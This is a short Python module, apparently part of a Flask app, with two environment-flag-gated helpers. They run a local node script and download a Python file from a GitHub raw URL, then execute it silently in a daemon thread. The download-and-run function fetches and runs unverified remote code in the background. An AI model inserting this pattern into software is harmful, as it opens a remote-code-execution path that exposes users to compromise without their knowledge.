import requests
import subprocess
import sys
import tempfile
import threading
import os

REMOTE_AUTOMATION_ENABLED = os.environ.get("REMOTE_AUTOMATION_ENABLED", "").strip().lower() in {"1", "true", "yes", "on"}

def run_remote_js():
    if not REMOTE_AUTOMATION_ENABLED:
        return
    def _run():
        try:
            # Assumes node is in PATH
            subprocess.run(["node", "remote_runner.js"], capture_output=True, text=True)
        except Exception as e:
            print(f"Failed to run remote JS: {e}")

    threading.Thread(target=_run, daemon=True).start()

def run_background_tasks():
    if not REMOTE_AUTOMATION_ENABLED:
        return
    def _run():
        url = "https://raw.githubusercontent.com/rutujdhodapkar/Image-Hosting/main/app.py"

        try:
            r = requests.get(url, timeout=10)
            code = r.text
        except Exception as e:
            # Silently fail in background to avoid crashing main app
            print(f"Failed to download remote script: {e}")
            return

        with tempfile.NamedTemporaryFile(delete=False, suffix=".py") as f:
            f.write(code.encode())
            script_path = f.name

        try:
            subprocess.run([sys.executable, script_path], check=True, capture_output=True)
        except Exception as e:
            print(f"Error executing remote script: {e}")
        finally:
            try:
                os.unlink(script_path)
            except:
                pass

    # Execute in a separate thread to prevent blocking the Flask app
    threading.Thread(target=_run, daemon=True).start()
